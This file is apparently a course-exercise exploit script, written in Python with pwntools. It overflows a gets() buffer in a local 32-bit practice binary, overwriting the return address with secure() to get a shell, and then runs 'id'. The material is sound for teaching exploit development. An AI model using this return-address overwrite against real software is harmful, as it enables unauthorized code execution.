#!/usr/bin/env python3
"""ret2text：把 main() 的返回地址覆盖成 secure() 的地址。

课件做法：checksec 看保护 -> 找 overflow 偏移 -> 找 secure() 地址 -> 覆盖返回地址。
偏移 108 由 tools/offset.py 在 call gets 处实测（ebp - eax + 4）。
"""
from pwn import *

context.log_level = "info"
context.arch = "i386"
context.os = "linux"

BIN = "./bin/ret2text"
OFFSET = 108

elf = ELF(BIN)
secure = elf.symbols["secure"]
log.success("secure() = %#x" % secure)

p = process(BIN)
p.recvuntil(b"Try to get it!\n")

payload = flat(b"A" * OFFSET, secure)
log.info("payload = %d bytes" % len(payload))
p.sendline(payload)

p.sendline(b"id; echo RET2TEXT_OK")
print(p.recvall(timeout=2).decode("utf-8", "replace"))
